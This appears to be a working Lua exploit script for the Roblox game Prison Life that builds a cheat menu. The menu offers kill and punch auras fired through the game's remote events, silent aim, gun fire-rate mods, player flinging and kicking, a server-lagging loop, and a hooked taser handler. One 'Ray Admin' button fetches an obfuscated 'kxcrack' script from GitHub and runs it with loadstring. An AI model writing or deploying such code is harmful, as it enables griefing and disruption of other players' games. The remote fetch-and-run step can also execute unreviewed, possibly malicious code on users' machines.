        {  0,  1,  1 }, {  0, -1,  1 }, { -1,  0,  1 }, {  1,  0,  1 },
        { -1,  1,  1 }, {  1,  1,  1 }, { -1, -1,  1 }, {  1, -1,  1 },
        {  0,  1, -1 }, {  0, -1, -1 }, { -1,  0, -1 }, {  1,  0, -1 },
        { -1,  1, -1 }, {  1,  1, -1 }, { -1, -1, -1 }, {  1, -1, -1 },
    }
    local ray_params = RaycastParams.new()
    ray_params.FilterType = Enum.RaycastFilterType.Exclude
    
    local ignore_table = {}
    for _, child in ipairs(Camera:GetChildren()) do
        if child.Name == "RayPart" then table.insert(ignore_table, child) end
    end
    table.insert(ignore_table, player.Character)
    table.insert(ignore_table, target_char)
    ray_params.FilterDescendantsInstances = ignore_table

    for i = 1, 2 do
        for _, signs in offsets do
            local offset = 0
            local x, y, z = signs[1], signs[2], signs[3]
            local self_multi = (i == 1) and 1 or -1
            local target_multi = 1
            while true do
                local origin = self_hrp_pos + Vector3.new(offset * x * self_multi, offset * y * self_multi, offset * z * self_multi)
                local destination = target_hrp_pos + Vector3.new(offset * x * target_multi, offset * y * target_multi, offset * z * target_multi)
                if (origin - self_hrp_pos).Magnitude > 8 then break end
                local direction1 = origin - destination
                local res1 = workspace:Raycast(destination, direction1, ray_params)
                if res1 then offset += 1; continue end
                local direction2 = destination - origin
                local res2 = workspace:Raycast(origin, direction2, ray_params)
                if not res1 and not res2 then
                    return origin, destination
                end
                offset += 1
            end
        end
    end
    return nil
end

local function make_showie(const1, const2)
    local new = Instance.new("Part")
    local looking = CFrame.lookAt(const1, const2)
    local distance = (const1 - const2).Magnitude
    looking = looking * CFrame.new(0, 0, -distance/2)
    new.Size = Vector3.new(.5, .5, distance)
    new.Parent = workspace
    new.CFrame = looking
    Debris:AddItem(new, .5)
    Instance.new("Highlight").Parent = new
    new.Anchored = true
    new.CanCollide = false
    new.CanQuery = false
end

local function shoot_plr(begin_pos, hit_pos, target_char, shot_count)
    local head = target_char:FindFirstChild("Left Leg")
    if not head then return end
    local shots_table = {}
    for i = 1, shot_count do
        table.insert(shots_table, {begin_pos, hit_pos, head})
    end
    local shoot_event = ReplicatedStorage:WaitForChild("GunRemotes"):WaitForChild("ShootEvent")
    for i = 1, 3 do
        shoot_event:FireServer(shots_table)
    end
end

local function reload()
    local remote_func = ReplicatedStorage:WaitForChild("GunRemotes"):WaitForChild("FuncReload")
    task.spawn(function() remote_func:InvokeServer() end)
end

local function get_target_player()
    local text = targetInput.Text
    if text ~= "" then
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= player and (p.Name:lower():sub(1, #text) == text:lower() or p.DisplayName:lower():sub(1, #text) == text:lower()) then
                return p
            end
        end
    end
    return nil
end

local pl_logic_loaded = false
local function init_pl_logic()
    if pl_logic_loaded then return end
    pl_logic_loaded = true

    local carSpeed = (function()
        local active = false
        local token = 0
        local seatConnection, characterConnection, currentSeat

        local function setCarControl(enabled)
            local screen = playerGui:FindFirstChild("Screen")
            local control = screen and screen:FindFirstChild("CarControlLoop")
            if control then pcall(function() control.Enabled = enabled end) end
        end

        local function clearSeat()
            token += 1
            currentSeat = nil
            setCarControl(true)
        end

        local function updateSeat(humanoid)
            local seat = humanoid and humanoid.SeatPart
            if seat == currentSeat then return end
            clearSeat()
            if not seat or not seat:IsA("VehicleSeat") then return end
            local body = seat.Parent
            local car = body and body.Parent
            local rightMotor = body and body:FindFirstChild("MR")
            local leftMotor = body and body:FindFirstChild("ML")
            rightMotor = rightMotor and rightMotor:FindFirstChild("Motor")
            leftMotor = leftMotor and leftMotor:FindFirstChild("Motor")
            local leftWheel = car and car:FindFirstChild("LW")
            local rightWheel = car and car:FindFirstChild("RW")
            local drive = car and car:FindFirstChild("RWD")
            local leftDrive = leftWheel and leftWheel:FindFirstChild("VS")
            local rightDrive = rightWheel and rightWheel:FindFirstChild("VS")
            if not car or not rightMotor or not leftMotor or not drive or not leftDrive or not rightDrive then
                warn("[CarSpeed] Unsupported car")
                return
            end
            token += 1
            local currentToken = token
            currentSeat = seat
            setCarControl(false)
            task.spawn(function()
                pcall(function()
                    while active and token == currentToken and humanoid.Parent and humanoid.SeatPart == seat
                        and seat.Parent and car.Parent and rightMotor.Parent and leftMotor.Parent
                        and drive.Parent and leftDrive.Parent and rightDrive.Parent do
                        local angle = -2000 / (seat.Velocity.Magnitude + 57.15) / 45 * seat.SteerFloat
                        rightMotor.DesiredAngle = angle
                        leftMotor.DesiredAngle = angle
                        local throttle = seat.Throttle
                        if throttle == 0 then
                            for _, motor in ipairs({drive, leftDrive, rightDrive}) do
                                motor.Throttle = 0
                                motor.Torque = 0
                            end
                            seat.Throttle = 0
                            seat.Torque = 1
                        else
                            local reverse = throttle == -1
                            if reverse then
                                seat.Throttle = 0
                                seat.Torque = 0
                            end
                            for _, motor in ipairs({drive, leftDrive, rightDrive}) do
                                motor.Throttle = reverse and -1 or 1
                                motor.Torque = reverse and 22.5 or 15
                                motor.MaxSpeed = reverse and 60 or 135
                            end
                        end
                        RunService.Heartbeat:Wait()
                    end
                end)
                pcall(function()
                    for _, motor in ipairs({drive, leftDrive, rightDrive}) do
                        motor.Throttle = 0
                        motor.Torque = 0
                    end
                end)
                if token == currentToken then
                    currentSeat = nil
                    setCarControl(true)
                end
            end)
        end

        local function bindCharacter(character)
            if seatConnection then seatConnection:Disconnect() seatConnection = nil end
            clearSeat()
            if not character then return end
            local characterToken = token
            task.spawn(function()
                local humanoid = character:FindFirstChildOfClass("Humanoid") or character:WaitForChild("Humanoid", 5)
                if not humanoid or not active or token ~= characterToken or player.Character ~= character then return end
                seatConnection = humanoid:GetPropertyChangedSignal("SeatPart"):Connect(function()
                    updateSeat(humanoid)
                end)
                updateSeat(humanoid)
            end)
        end

        return function(enabled)
            enabled = enabled == true
            if active == enabled then return end
            active = enabled
            if enabled then
                characterConnection = player.CharacterAdded:Connect(bindCharacter)
                bindCharacter(player.Character)
            else
                if characterConnection then characterConnection:Disconnect() characterConnection = nil end
                if seatConnection then seatConnection:Disconnect() seatConnection = nil end
                clearSeat()
            end
        end
    end)()
    gui.Destroying:Connect(function() carSpeed(false) end)

    local autoKeycard = (function()
        local enabled, confirmed = false, false
        local lastAttempt = -math.huge
        local connections = {}

        local function hasKeycardIn(holder)
            if not holder then return false end
            for _, item in ipairs(holder:GetChildren()) do
                local name = item.Name:lower()
                if item:IsA("Tool") and (name:find("keycard", 1, true) or name:find("key card", 1, true)) then
                    return true
                end
            end
            return false
        end

        local function hasKeycard()
            return hasKeycardIn(player:FindFirstChildOfClass("Backpack")) or hasKeycardIn(player.Character)
        end

        local function step()
            local team = player.Team and player.Team.Name
            if not enabled or (team ~= "Inmates" and team ~= "Criminals") or confirmed then return end
            if hasKeycard() then confirmed = true return end
            local now = os.clock()
            if now - lastAttempt < 0.5 then return end
            lastAttempt = now
            local keycard = workspace:FindFirstChild("Key card")
            local remotes = ReplicatedStorage:FindFirstChild("Remotes")
            local giver = remotes and remotes:FindFirstChild("GiverPressed")
            if keycard and giver then pcall(function() giver:FireServer(keycard) end) end
        end

        return function(value)
            value = value == true
            if enabled == value then return end
            enabled = value
            if enabled then
                confirmed = hasKeycard()
                lastAttempt = -math.huge
                table.insert(connections, RunService.Heartbeat:Connect(step))
                table.insert(connections, player.CharacterAdded:Connect(function()
                    confirmed = false
                    lastAttempt = -math.huge
                end))
                table.insert(connections, player:GetPropertyChangedSignal("Team"):Connect(function()
                    confirmed = hasKeycard()
                    lastAttempt = -math.huge
                end))
            else
                for _, connection in ipairs(connections) do connection:Disconnect() end
                table.clear(connections)
                confirmed = false
            end
        end
    end)()

    local antiRiot = (function()
        local enabled = false
        local addedConnection
        local originals = setmetatable({}, {__mode = "k"})

        local function applyShield(part)
            if not enabled or part.Name ~= "RiotShieldPart" or not part:IsA("BasePart") then return end
            local owner = part.Parent and Players:GetPlayerFromCharacter(part.Parent)
            if not owner or owner == player then return end
            if not originals[part] then
                local original = {canQuery = part.CanQuery}
                original.connection = part:GetPropertyChangedSignal("CanQuery"):Connect(function()
                    if enabled and part.Parent and part.CanQuery then part.CanQuery = false end
                end)
                originals[part] = original
            end
            part.CanQuery = false
        end

        return function(value)
            value = value == true
            if enabled == value then return end
            enabled = value
            if enabled then
                addedConnection = workspace.DescendantAdded:Connect(applyShield)
                for _, other in ipairs(Players:GetPlayers()) do
                    local character = other ~= player and other.Character
                    local shield = character and character:FindFirstChild("RiotShieldPart")
                    if shield then applyShield(shield) end
                end
            else
                if addedConnection then addedConnection:Disconnect() addedConnection = nil end
                for part, original in pairs(originals) do
                    original.connection:Disconnect()
                    if part.Parent then pcall(function() part.CanQuery = original.canQuery end) end
                    originals[part] = nil
                end
            end
        end
    end)()

    local antiTaze = (function()
        local enabled = false
        local generation = 0
        local targetFunction, originalFunction

        return function(value)
            if not value then
                local wasEnabled = enabled
                enabled = false
                generation += 1
                if targetFunction and originalFunction and type(hookfunction) == "function" then
                    pcall(hookfunction, targetFunction, originalFunction)
                end
                targetFunction = nil
                originalFunction = nil
                if wasEnabled and player.Character then player:SetAttribute("BackpackEnabled", true) end
                return true
            end
            if enabled then return true end
            if type(getconnections) ~= "function" or type(hookfunction) ~= "function" then
                return false, "getconnections and hookfunction are required"
            end
            generation += 1
            local currentGeneration = generation
            local remotes = ReplicatedStorage:WaitForChild("GunRemotes", 5)
            local event = remotes and remotes:WaitForChild("PlayerTased", 5)
            if generation ~= currentGeneration then return false, "cancelled" end
            if not event then return false, "PlayerTased not found" end
            local connection
            local deadline = os.clock() + 2
            repeat
                local ok, connections = pcall(getconnections, event.OnClientEvent)
                if ok and type(connections) == "table" then
                    for _, candidate in ipairs(connections) do
                        if type(candidate.Function) == "function" then connection = candidate break end
                    end
                end
                if connection then break end
                task.wait(0.05)
            until os.clock() >= deadline or generation ~= currentGeneration
            if generation ~= currentGeneration then return false, "cancelled" end
            if not connection then return false, "PlayerTased handler not found" end
            targetFunction = connection.Function
            enabled = true
            local original
            local ok = pcall(function()
                original = hookfunction(targetFunction, function(...)
                    if enabled and generation == currentGeneration then
                        local character = player.Character
                        if not character then return end
                        player:SetAttribute("BackpackEnabled", false)
                        local humanoid = character:FindFirstChildOfClass("Humanoid")
                        if humanoid then humanoid:UnequipTools() end
                        task.delay(3.5, function()
                            if enabled and generation == currentGeneration and player.Character == character then
                                player:SetAttribute("BackpackEnabled", true)
                            end
                        end)
                        return
                    end
                    if original then return original(...) end
                end)
            end)
            if not ok or type(original) ~= "function" then
                enabled = false
                targetFunction = nil
                return false, "PlayerTased hook failed"
            end
            originalFunction = original
            return true
        end
    end)()

    gui.Destroying:Connect(function()
        autoKeycard(false)
        antiRiot(false)
        antiTaze(false)
    end)

    local shieldFeature = (function()
        local enabled = false
        local generation = 0
        local heartbeatConnection, box
        local spawners = {}
        local lastSearch = 0
        local offset = CFrame.new(0, 2, -1.5) * CFrame.Angles(math.rad(90), math.rad(90), 0)

        local function findBox()
            local cars = workspace:FindFirstChild("CarContainer")
            return cars and cars:FindFirstChild("Box", true)
        end

        local function refreshSpawners()
            table.clear(spawners)
            local items = workspace:FindFirstChild("Prison_ITEMS")
            local buttons = items and items:FindFirstChild("buttons")
            if buttons then
                for _, part in ipairs(buttons:GetDescendants()) do
                    if part:IsA("BasePart") and part.Name == "Car Spawner" then
                        table.insert(spawners, part)
                    end
                end
            end
        end

        local function nearSpawner(position)
            if #spawners == 0 then refreshSpawners() end
            for index = #spawners, 1, -1 do
                local part = spawners[index]
                if not part.Parent then
                    table.remove(spawners, index)
                elseif (part.Position - position).Magnitude <= 20 then
                    return true
                end
            end
            return false
        end

        local function spawnCar(currentGeneration)
            local character = player.Character
            local root = character and character:FindFirstChild("HumanoidRootPart")
            if not root then return false, "character not ready" end
            local origin = root.CFrame
            local cars = workspace:FindFirstChild("CarContainer") or workspace:WaitForChild("CarContainer", 2)
            local items = workspace:FindFirstChild("Prison_ITEMS")
            local buttons = items and items:FindFirstChild("buttons")
            local remotes = ReplicatedStorage:FindFirstChild("Remotes")
            local interact = remotes and remotes:FindFirstChild("InteractWithItem")
            if not cars or not buttons or not interact then return false, "car spawner unavailable" end
            local children = buttons:GetChildren()
            local plates = {}
            for _, index in ipairs({4, 5}) do
                local plate = children[index] and children[index]:FindFirstChild("Car Spawner")
                if plate then table.insert(plates, plate) end
            end
            table.sort(plates, function(first, second)
                return (first.Position - origin.Position).Magnitude < (second.Position - origin.Position).Magnitude
            end)
            local plate = plates[1]
            if not plate then return false, "car spawner not found" end
            local existing = {}
            for _, car in ipairs(cars:GetChildren()) do
                if car:IsA("Model") then existing[car] = true end
            end
            local newCar
            local ok, err = pcall(function()
                root.CFrame = plate.CFrame
                root.AssemblyLinearVelocity = Vector3.zero
                root.AssemblyAngularVelocity = Vector3.zero
                task.wait(0.08)
                if not enabled or generation ~= currentGeneration or not root.Parent or player.Character ~= character then return end
                interact:InvokeServer(plate)
                task.wait(0.10)
                if not enabled or generation ~= currentGeneration or player.Character ~= character then return end
                interact:InvokeServer(plate)
                local deadline = os.clock() + 3
                repeat
                    for _, car in ipairs(cars:GetChildren()) do
                        if car:IsA("Model") and not existing[car] then newCar = car break end
                    end
                    if newCar then break end
                    task.wait(0.05)
                until os.clock() >= deadline or not enabled or generation ~= currentGeneration
                if newCar and newCar.Parent and enabled and generation == currentGeneration then
                    local pivot = newCar:GetPivot()
                    pcall(function() newCar:PivotTo(CFrame.new(1009, 98, 2253) * pivot.Rotation) end)
                    task.wait(0.08)
                    if enabled and generation == currentGeneration then
                        local found = newCar:FindFirstChild("Box", true)
                        box = found and found:IsA("BasePart") and found or findBox()
                    end
                end
            end)
            if root.Parent and player.Character == character then
                root.CFrame = origin
                root.AssemblyLinearVelocity = Vector3.zero
                root.AssemblyAngularVelocity = Vector3.zero
            end
            if not ok then return false, tostring(err) end
            if not box then return false, "shield box not found" end
            return true
        end

        return function(value)
            value = value == true
            if enabled == value then return end
            enabled = value
            generation += 1
            if not enabled then
                if heartbeatConnection then heartbeatConnection:Disconnect() heartbeatConnection = nil end
                box = nil
                table.clear(spawners)
                return
            end
            local currentGeneration = generation
            box = findBox()
            lastSearch = 0
            refreshSpawners()
            heartbeatConnection = RunService.Heartbeat:Connect(function()
                local character = player.Character
                local root = character and character:FindFirstChild("HumanoidRootPart")
                if not root then return end
                local destination = root.CFrame * offset
                local delta = box and box.Parent and box.Position - destination.Position
                local now = os.clock()
                if (not delta or delta:Dot(delta) > 25) and now - lastSearch >= 0.5 then
                    lastSearch = now
                    if nearSpawner(root.Position) then box = findBox() end
                end
                if box and box.Parent then
                    box.CFrame = destination
                    box.AssemblyLinearVelocity = Vector3.zero
                    box.AssemblyAngularVelocity = Vector3.zero
                end
            end)
            task.spawn(function()
                local ok, reason = spawnCar(currentGeneration)
                if not ok and enabled and generation == currentGeneration then
                    notify("Shield: " .. tostring(reason), 5)
                end
            end)
        end
    end)()
    gui.Destroying:Connect(function() shieldFeature(false) end)

    local auto_fling_thread = nil
    local auto_fling = makeRowToggle(plScroll, "auto fling inmates", 1, function(val)
        if auto_fling_thread then task.cancel(auto_fling_thread); auto_fling_thread = nil end
        if val then
            auto_fling_thread = task.spawn(function()
                local inmates_team = prison_life_teams.Inmates
                if not inmates_team then return end
                local began_just = true
                while true do
                    if not began_just then task.wait(.2) else began_just = false end
                    local valids = {}
                    for _, p in ipairs(inmates_team:GetPlayers()) do
                        if p == player then continue end
                        local char = p.Character
                        if not char or not char.PrimaryPart then continue end
                        local humanoid = char:FindFirstChildOfClass("Humanoid")
                        if not humanoid or humanoid.Health <= 0 or humanoid.Sit then continue end
                        if char.PrimaryPart.AssemblyAngularVelocity.Magnitude > 100 or char.PrimaryPart.AssemblyLinearVelocity.Magnitude > 100 then continue end
                        table.insert(valids, p)
                    end
                    if #valids == 0 then continue end
                    local random_valid_person = valids[math.random(1, #valids)]
                    task.spawn(kick_perform, Vector3.zero, Vector3.new(20000, 20000, 20000), CFrame.new(0, -2, 8), random_valid_person)
                end
            end)
        end
    end, false)

    local punch_thread = nil
    local punch_aura = makeRowToggle(plScroll, "punch aura", 2, function(val)
        if punch_thread then task.cancel(punch_thread); punch_thread = nil end
        if val then
            punch_thread = task.spawn(function()
                local melee_event = ReplicatedStorage:WaitForChild("meleeEvent")
                local guards_team = prison_life_teams.Guards
                while task.wait(.1) do
                    local self_primary = hrps[player]
                    if not self_primary then continue end
                    local self_hrp_pos = self_primary.Position
                    local closest_target, closest_range = nil, math.huge
                    local self_team = player.Team
                    local isGuard = guards_team ~= nil and self_team == guards_team
                    for _, p in ipairs(Players:GetPlayers()) do
                        if p == player then continue end
                        if isGuard and p.Team == guards_team then continue end
                        local target_char = p.Character
                        if not target_char or target_char:FindFirstChildOfClass("ForceField") then continue end
                        local target_primary = hrps[p]
                        if not target_primary then continue end
                        local target_humanoid = target_char:FindFirstChildOfClass("Humanoid")
                        if not target_humanoid or target_humanoid.Health <= 0 then continue end
                        local distance = (target_primary.Position - self_hrp_pos).Magnitude
                        if distance > 20 or distance > closest_range then continue end
                        closest_target = p
                        closest_range = distance
                    end
                    if closest_target then
                        pcall(function()
                            melee_event:FireServer(closest_target, 1, 1)
                        end)
                    end
                end
            end)
        end
    end, false)

    local shoot_thread = nil
    local kill_aura = makeRowToggle(plScroll, "kill aura", 3, function(val)
        if shoot_thread then task.cancel(shoot_thread); shoot_thread = nil end
        if val then
            shoot_thread = task.spawn(function()
                while task.wait(.1) do
                    local self_char = player.Character
                    if not self_char then continue end
                    local current_gun = self_char:FindFirstChildOfClass("Tool")
                    if not current_gun or current_gun:GetAttribute("ToolType") ~= "Gun" then continue end
                    local ammo = current_gun:GetAttribute("CurrentAmmo")
                    if ammo and ammo <= 0 then reload(); continue end
                    local target_player = get_target_player()
                    local targets = target_player and {target_player} or Players:GetPlayers()
                    for _, p in ipairs(targets) do
                        if p == player or (player.Team and p.Team == player.Team) then continue end
                        local target_char = p.Character
                        if not target_char or target_char:FindFirstChildOfClass("ForceField") then continue end
                        local target_hrp = hrps[p]
                        if not target_hrp then continue end
                        local target_humanoid = target_char:FindFirstChildOfClass("Humanoid")
                        if not target_humanoid or target_humanoid.Health <= 0 then continue end
                        local origin, destination = get_optimized_position(self_char.HumanoidRootPart, target_hrp, target_char)
                        if not origin or not destination then continue end
                        make_showie(destination, origin)
                        shoot_plr(origin, destination, target_char, current_gun:GetAttribute("ProjectileCount") or 1)
                    end
                end
            end)
        end
    end, false)

    local fight_thread = nil
    local fight_opp = makeRowToggle(plScroll, "fight opp (melee)", 4, function(val)
        if fight_thread then task.cancel(fight_thread); fight_thread = nil end
        if val then
            fight_thread = task.spawn(function()
                local giver_pressed = ReplicatedStorage:WaitForChild("Events"):WaitForChild("GiverPressed")
                while task.wait(.1) do
                    local self_char = player.Character
                    if not self_char then continue end
                    local self_hrp = hrps[player]
                    if not self_hrp then continue end
                    local current_melee = self_char:FindFirstChildOfClass("Tool")
                    if not current_melee then
                        for _, obj in ipairs(workspace:GetChildren()) do
                            if obj.Name == "Hammer" or obj.Name == "Crude Knife" then
                                if obj:IsA("Model") then
                                    pcall(function()
                                        self_hrp.CFrame = obj:GetPivot() + Vector3.new(0, -6, 0)
                                        giver_pressed:FireServer(obj)
                                    end)
                                end
                            end
                        end
                    end
                    local target_player = get_target_player()
                    local targets = target_player and {target_player} or Players:GetPlayers()
                    for _, p in ipairs(targets) do
                        if p == player or (player.Team and p.Team == player.Team) then continue end
                        local target_char = p.Character
                        if not target_char then continue end
                        local target_hrp = hrps[p]
                        if not target_hrp then continue end
                        local hum = target_char:FindFirstChildOfClass("Humanoid")
                        if not hum or hum.Health <= 0 then continue end
                        punch_retard(p, target_hrp, self_hrp, hum, target_char)
                    end
                end
            end)
        end
    end, false)

    local lag_thread = nil
    local lag_server = makeRowToggle(plScroll, "lag server", 5, function(val)
        if lag_thread then task.cancel(lag_thread); lag_thread = nil end
        if val then
            lag_thread = task.spawn(function()
                while true do
                    task.wait(.2)
                    kick_perform(Vector3.zero, Vector3.zero, CFrame.identity, nil, true)
                end
            end)
        end
    end, false)
    local SpeedSlider = makeRowSlider(plScroll, "Speed", 6, 16, 100, 16, function(val)
        LWS = val
    end)
    local SilentAimToggle = makeRowToggle(plScroll, "Silent Aim", 7, function(meow)SilentAimEnabled=meow;end, false)
    local FOVToggle = makeRowToggle(plScroll, "Silent Aim FOV", 8, function(FOVE) FOVTog = FOVE end, true)
    local FOVCircle = Drawing.new("Circle")
    FOVCircle.Radius = FOV
    FOVCircle.Visible = SilentAimEnabled and FOVTog
    FOVCircle.Color = Color3.new(1, 0, 0)
    game:GetService("RunService").RenderStepped:Connect(function()
    
        FOVCircle.Position = UserInputService:GetMouseLocation()
        FOVCircle.Visible = SilentAimEnabled and FOVTog
    end)
    local GunMods = makeRowButton(plScroll, "Gun Mods (dont run in lobby)", 10, function()
        local Tools
        pcall(function()
            Tools = game:GetService("ReplicatedStorage"):WaitForChild("SharedModules", (5)):WaitForChild("ToolProperties", (5))
        end)
        if not Tools then return end
        local Guns = {
            "AK-47",
            "Remington 870",
            "M9",
            "M700",
            "M4A1",
            "FAL",
            "MP5",
            "Revolver"
        }
        for _, Gun in next, Guns do
            local GunInst = Tools:FindFirstChild(Gun)
            local GunConf = require(GunInst)
            if GunConf then
                GunConf.FireRate = 0.005
                GunConf.AutoFire = true
            end
        end
    end)
    makeRowButton(plScroll, "Loadout MP5 Rem", 11, function()
        getguns("lx2")
    end)
    makeRowButton(plScroll, "Loadout AK Rem", 12, function()
        getguns("lx3")
    end)
    makeRowButton(plScroll, "GP M4 Rem", 13, function()
        getguns("lx1")
    end)
    makeRowButton(plScroll, "GP FAL Rem", 21, function()
        getguns("lx4")
    end)
    makeRowButton(plScroll, "GP FAL M4", 22, function()
        getguns("lx5")
    end)
    local AutoHvH = makeRowToggle(plScroll, "Auto HvH", 14, function(Value)
        if Value then start(get_target_player()) else stop() end
    end)
    makeRowToggle(plScroll, "Car Speed", 15, carSpeed, false)
    makeRowToggle(plScroll, "Auto Keycard", 16, autoKeycard, false)
    local antiTazeToggle
    antiTazeToggle = makeRowToggle(plScroll, "Anti Taze", 17, function(value)
        local ok, reason = antiTaze(value)
        if value and not ok and reason ~= "cancelled" then
            antiTazeToggle:set(false, true)
            notify("Anti Taze: " .. tostring(reason), 5)
        end
    end, false)
    makeRowToggle(plScroll, "Anti Riot", 18, antiRiot, false)
    makeRowToggle(plScroll, "Shield", 19, shieldFeature, false)
    makeRowButton(plScroll, "Ray Admin", 20, function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/ray137137173713713/kx2027/refs/heads/main/kxcrack_polsec-obfuscated.lua"))()
    end)
end
local playerScroll = make("ScrollingFrame", {
	Name = "PlayerScroll",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ScrollBarThickness = 3,
	ScrollBarImageColor3 = C.scrollThumb,
	CanvasSize = UDim2.new(0, 0, 0, 0),
	AutomaticCanvasSize = Enum.AutomaticSize.Y,
	ZIndex = 3,
}, leftHalf)

local playerPadding = make("UIPadding", {
	PaddingTop = UDim.new(0, 4),
	PaddingBottom = UDim.new(0, 4),
	PaddingLeft = UDim.new(0, 4),
	PaddingRight = UDim.new(0, 4),
}, playerScroll)

local playerLayout = make("UIListLayout", {
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 2),
}, playerScroll)

local playerButtons = {}
local selectedPlayer = nil

local function refreshPlayerList()
	for _, btn in pairs(playerButtons) do
		btn:Destroy()
	end
	playerButtons = {}
	
	local i = 0
	for _, p in ipairs(Players:GetPlayers()) do
		if p == player then continue end
		i += 1
		local btn = make("TextButton", {
			Name = p.Name,
			Size = UDim2.new(1, 0, 0, 24),
			BackgroundColor3 = C.tab,
			BackgroundTransparency = 0.6,
			BorderSizePixel = 0,
			Text = p.DisplayName .. " (@" .. p.Name .. ")",
			Font = Enum.Font.Ubuntu,
			TextSize = 11,
			TextColor3 = C.text,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			AutoButtonColor = false,
			LayoutOrder = i,
			ZIndex = 4,
		}, playerScroll)
		squareCorners(btn)
		
		local pad = make("UIPadding", { PaddingLeft = UDim.new(0, 6) }, btn)
		
		local stroke = make("UIStroke", {
			Color = C.outline,
			Thickness = 1,
			Transparency = 0.6,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		}, btn)
		
		btn.MouseEnter:Connect(function()
			if selectedPlayer ~= p then
				TweenService:Create(btn, TweenInfo.new(0.1), { BackgroundTransparency = 0.3 }):Play()
			end
		end)
		
		btn.MouseLeave:Connect(function()
			if selectedPlayer ~= p then
				TweenService:Create(btn, TweenInfo.new(0.1), { BackgroundTransparency = 0.6 }):Play()
			end
		end)
		
		btn.Activated:Connect(function()
			if selectedPlayer == p then return end
			selectedPlayer = p
			
			for _, other in pairs(playerButtons) do
				TweenService:Create(other, TweenInfo.new(0.1), { BackgroundTransparency = 0.6 }):Play()
				local s = other:FindFirstChildOfClass("UIStroke")
				if s then s.Transparency = 0.6; s.Color = C.outline end
			end
			
			TweenService:Create(btn, TweenInfo.new(0.1), { BackgroundTransparency = 0.2 }):Play()
			stroke.Transparency = 0
			stroke.Color = C.accent
			
			showDetails(p)
		end)
		
		playerButtons[p] = btn
	end
end

local detailsPanel = make("Frame", {
	Name = "DetailsPanel",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundColor3 = C.editor,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Visible = false,
	ZIndex = 10,
}, leftHalf)

local detailsBack = make("TextButton", {
	Name = "Back",
	Position = UDim2.fromOffset(6, 6),
	Size = UDim2.fromOffset(40, 18),
	BackgroundColor3 = C.tab,
	BackgroundTransparency = 0.4,
	BorderSizePixel = 0,
	Text = "< back",
	Font = Enum.Font.Ubuntu,
	TextSize = 10,
	TextColor3 = C.muted,
	ZIndex = 11,
}, detailsPanel)
squareCorners(detailsBack)
outline(detailsBack)

local detailsName = make("TextLabel", {
	Name = "Name",
	Position = UDim2.fromOffset(6, 30),
	Size = UDim2.new(1, -12, 0, 20),
	BackgroundTransparency = 1,
	Text = "",
	Font = Enum.Font.Ubuntu,
	TextSize = 16,
	TextColor3 = C.accent,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 11,
}, detailsPanel)

local detailsInfo = make("TextLabel", {
	Name = "Info",
	Position = UDim2.fromOffset(6, 50),
	Size = UDim2.new(1, -12, 0, 16),
	BackgroundTransparency = 1,
	Text = "",
	Font = Enum.Font.Ubuntu,
	TextSize = 10,
	TextColor3 = C.muted,
	TextXAlignment = Enum.TextXAlignment.Left,
	ZIndex = 11,
}, detailsPanel)

local btnContainer = make("Frame", {
	Name = "BtnContainer",
	Position = UDim2.new(0, 6, 1, -34),
	Size = UDim2.new(1, -12, 0, 24),
	BackgroundTransparency = 1,
	ZIndex = 11,
}, detailsPanel)

local btnLayout = make("UIListLayout", {
	FillDirection = Enum.FillDirection.Horizontal,
	SortOrder = Enum.SortOrder.LayoutOrder,
	Padding = UDim.new(0, 4),
}, btnContainer)

local function makeActionBtn(text, order)
	local b = make("TextButton", {
		Size = UDim2.new(0.33, -3, 1, 0),
		BackgroundColor3 = C.tab,
		BackgroundTransparency = 0.4,
		BorderSizePixel = 0,
		Text = text,
		Font = Enum.Font.Ubuntu,
		TextSize = 10,
		TextColor3 = C.text,
		LayoutOrder = order,
		AutoButtonColor = false,
		ZIndex = 12,
	}, btnContainer)
	squareCorners(b)
	outline(b)
	
	b.MouseEnter:Connect(function()
		TweenService:Create(b, TweenInfo.new(0.1), { BackgroundTransparency = 0.2 }):Play()
	end)
	b.MouseLeave:Connect(function()
		TweenService:Create(b, TweenInfo.new(0.1), { BackgroundTransparency = 0.4 }):Play()
	end)
	
	return b
end

local viewBtn = makeActionBtn("view", 1)
local gotoBtn = makeActionBtn("goto", 2)
local kickBtn = makeActionBtn("kick", 3)

function showDetails(p)
	detailsName.Text = p.DisplayName .. " (@" .. p.Name .. ")"
	local humanoid = p.Character and p.Character:FindFirstChild("Humanoid")
	local health = humanoid and math.floor(humanoid.Health) or 0
	detailsInfo.Text = "Health: " .. health .. " | ID: " .. p.UserId
	kickBtn.Text = (kick_get_target() == p) and "stop kick" or "kick"
	
	playerScroll.Visible = false
	detailsPanel.Visible = true
end

detailsBack.Activated:Connect(function()
	detailsPanel.Visible = false
	playerScroll.Visible = true
	selectedPlayer = nil
	for _, btn in pairs(playerButtons) do
		TweenService:Create(btn, TweenInfo.new(0.1), { BackgroundTransparency = 0.6 }):Play()
		local s = btn:FindFirstChildOfClass("UIStroke")
		if s then s.Transparency = 0.6; s.Color = C.outline end
	end
end)

viewBtn.Activated:Connect(function()
	if not selectedPlayer or not selectedPlayer.Character then return end
	local hum = selectedPlayer.Character:FindFirstChild("Humanoid")
	if not hum then return end
	
	if viewed_player == selectedPlayer then
		viewed_player = nil
		local selfHum = player.Character and player.Character:FindFirstChild("Humanoid")
		if selfHum then
			Camera.CameraSubject = selfHum
		end
	else
		viewed_player = selectedPlayer
		Camera.CameraSubject = hum
	end
end)

gotoBtn.Activated:Connect(function()
	if not selectedPlayer or not selectedPlayer.Character or not player.Character then return end
	player.Character:PivotTo(selectedPlayer.Character:GetPivot())
end)

kickBtn.Activated:Connect(function()
	if not selectedPlayer then return end
	local target = selectedPlayer
	if kick_get_target() == target then
		kick_stop()
		kickBtn.Text = "kick"
		return
	end
	local started = kick_start(target, function()
		if selectedPlayer == target or kick_get_target() == nil then
			kickBtn.Text = "kick"
		end
	end)
	if started then
		kickBtn.Text = "stop kick"
	end
end)

